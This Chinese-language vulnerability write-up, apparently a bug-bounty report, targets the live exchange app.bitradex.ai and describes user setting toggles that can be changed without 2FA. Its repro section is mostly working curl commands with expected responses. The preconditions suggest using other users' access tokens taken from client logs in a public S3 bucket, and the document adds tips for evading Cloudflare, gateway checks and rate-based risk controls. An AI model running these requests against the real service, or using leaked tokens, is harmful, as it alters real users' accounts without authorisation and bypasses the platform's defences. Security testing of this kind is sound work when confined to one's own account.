# BitradeX 用户级配置开关免 2FA（跨服务系统性模式）

## 结论

app.bitradex.ai 上多组「用户级设置」写接口只做 Bearer 登录态校验，**不校验 2FA / 操作凭证**，
请求 DTO 里根本不存在 `faResultId` 字段。任何持有效普通用户 token 的人可持久改写下列开关，
GET 回读立即生效，且可逆。

| 服务 | 开关 | 读 | 写 |
|---|---|---|---|
| future-u（合约） | 资金费率通知 funding-rate | `GET /v1/future-u/user/user/setting/notify/funding-rate` | `POST .../notify/funding-rate/update?enable=<bool>` |
| future-u（合约） | 盈利通知 profit-trigger | 同上，路径替换 | 同上 |
| future-u（合约） | 交易通知 trade | 同上，路径替换 | 同上 |
| event-contract | 事件合约下单确认 orderConfirmEnabled | `GET /v1/event-contract/event-contract/setting` | `POST /v1/event-contract/event-contract/setting/order-confirm` body `{"orderConfirmEnabled":false}` |

## 前置条件

- 任一有效普通用户 `Authorization: Bearer <accessToken>`（accountLevel=1，无需管理员）。
  本靶标可用公开 S3 桶客户端日志导出包里的 token，或自注册账户。
- 直连 `app.bitradex.ai` 源站，不走 `www` 前置（部分路径 444 / Cloudflare 456）。
- 头部最小集：移动端 UA、`Authorization`、`device: app`、`lang: en`。
- **不要带 `user-id` / `account-id` 头** —— 网关对非空 user-id 一律 499 `Illegal request`。
- 限速 ≥3s/请求，避免风控。

## 复现步骤（每个开关三连：读基线 → 写 → 回读）

```bash
UA='Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/131.0 Mobile Safari/537.36'
B=https://app.bitradex.ai
H=(-H "Authorization: Bearer $TOKEN" -H 'device: app' -H 'lang: en')

# 1) 基线
curl -sk --noproxy '*' -A "$UA" "${H[@]}" "$B/v1/future-u/user/user/setting/notify/profit-trigger"
# → {"code":0,"msg":"success","data":true}

# 2) 免 2FA 写（无 body、无 faResultId）
curl -sk --noproxy '*' -A "$UA" "${H[@]}" -X POST \
  "$B/v1/future-u/user/user/setting/notify/profit-trigger/update?enable=false"
# → {"code":0,"msg":"success","data":false}

# 3) 回读（这是判定是否真落库的关键）
curl -sk --noproxy '*' -A "$UA" "${H[@]}" "$B/v1/future-u/user/user/setting/notify/profit-trigger"
# → {"code":0,"data":false}

# 4) 还原
curl -sk --noproxy '*' -A "$UA" "${H[@]}" -X POST \
  "$B/v1/future-u/user/user/setting/notify/profit-trigger/update?enable=true"

# 5) 事件合约下单确认开关
curl -sk --noproxy '*' -A "$UA" "${H[@]}" "$B/v1/event-contract/event-contract/setting"
# → {"code":0,"data":{"orderConfirmEnabled":true}}
curl -sk --noproxy '*' -A "$UA" "${H[@]}" -X POST \
  -H 'Content-Type: application/json' -d '{"orderConfirmEnabled":false}' \
  "$B/v1/event-contract/event-contract/setting/order-confirm"
# → {"code":0,"data":null}；回读 → false；随后已置回 true
```

## 判据与边界

- **成立**：POST `code:0` 且随后独立 GET 回读到翻转值（两步必须都有）。
- **不成立/误报**：POST 回 code:0 但 GET 回读未变 —— 只是响应层回显。
- **失败常见原因**：
  - 499 `Illegal request` → 带了 `user-id`/`account-id` 头，去掉。
  - 444 / 456 → 走了 `www` 前置或缺 UA，改直连 `app.` 并带浏览器/移动端 UA。
  - 401 `Token expire.` → token 失效，换一枚。
- 本组字段**不影响资金归属**（不是提现地址、不是收款账户），故定级 low；
  与同族的提现地址簿 `PUT /v1/spot/wallet/withdraw/address/{id}` 仅改 name 时免 2FA 一致，
  说明这是**跨服务系统性模式**而非单点疏漏，可作为「新配置项默认无 2FA」的排查清单。

## 测试纪律

只改自己账号的开关，每次写完立即回滚（enable=true / orderConfirmEnabled=true）并回读确认，
避免对被测账号留下残留状态。
